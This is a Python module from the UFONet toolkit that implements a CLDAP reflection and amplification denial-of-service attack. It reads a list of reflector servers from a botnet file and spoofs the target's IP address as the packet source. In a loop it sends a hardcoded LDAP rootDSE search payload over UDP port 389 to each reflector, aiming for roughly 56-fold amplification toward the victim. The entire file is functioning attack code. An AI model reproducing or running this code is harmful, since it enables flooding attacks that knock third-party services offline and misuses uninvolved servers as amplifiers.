#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

cldap_file = "botnet/cldap.txt"

# UFONet CLDAP Amplification (WORMHOLE) - amp factor ~56x (LDAP rootDSE searchRequest)
def wormholize(ip, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        from core._botnet import load_botnet_file, warn_placeholders
        reflectors, _empty, _all_placeholder = load_botnet_file(cldap_file)
        if _empty:
            print("[Error] [AI] [WORMHOLE] botnet/cldap.txt is empty -> [Aborting!]")
            return
        if _all_placeholder:
            warn_placeholders("WORMHOLE", cldap_file, kind="cldap")
            return
        payload = (b'\x30\x84\x00\x00\x00\x2d\x02\x01\x01\x63\x84\x00\x00\x00\x24'
                   b'\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01'
                   b'\x01\x00\x87\x0b\x6f\x62\x6a\x65\x63\x74\x43\x6c\x61\x73\x73'
                   b'\x30\x00')
        for x in range(int(rounds)):
            cfg.pace()
            n += 1
            print("[Info] [AI] [WORMHOLE] Bending 'spacetime' ["+str(n)+"] toward target! -> [SLOWING!]")
            for r in reflectors:
                try:
                    sport = random.randint(2000, 65535)
                    packet = IP(dst=r, src=ip) / UDP(sport=sport, dport=389) / Raw(load=payload)
                    send(packet, verbose=0)
                    print("[Info] [AI] [WORMHOLE] Bent 'spacetime' ["+str(n)+"] IS INTERACTING WITH ["+r+"] -> [AMPLIFYING!]")
                except Exception:
                    print("[Info] [AI] [WORMHOLE] Bent 'spacetime' ["+str(n)+"] FAILED to reach ["+r+"] -> [PASSING!]")
    except Exception:
        print("[Error] [AI] [WORMHOLE] Failing to engage... -> Is still target online? -> [Checking!]")

class CLDAP(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] CLDAP Amplification (WORMHOLE) is ready to fire: [", rounds, "spacetimes ]")
        target = target_host_port(target)[0]
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [WORMHOLE] " + str(_gate))
            return
        wormholize(ip, rounds, cfg)
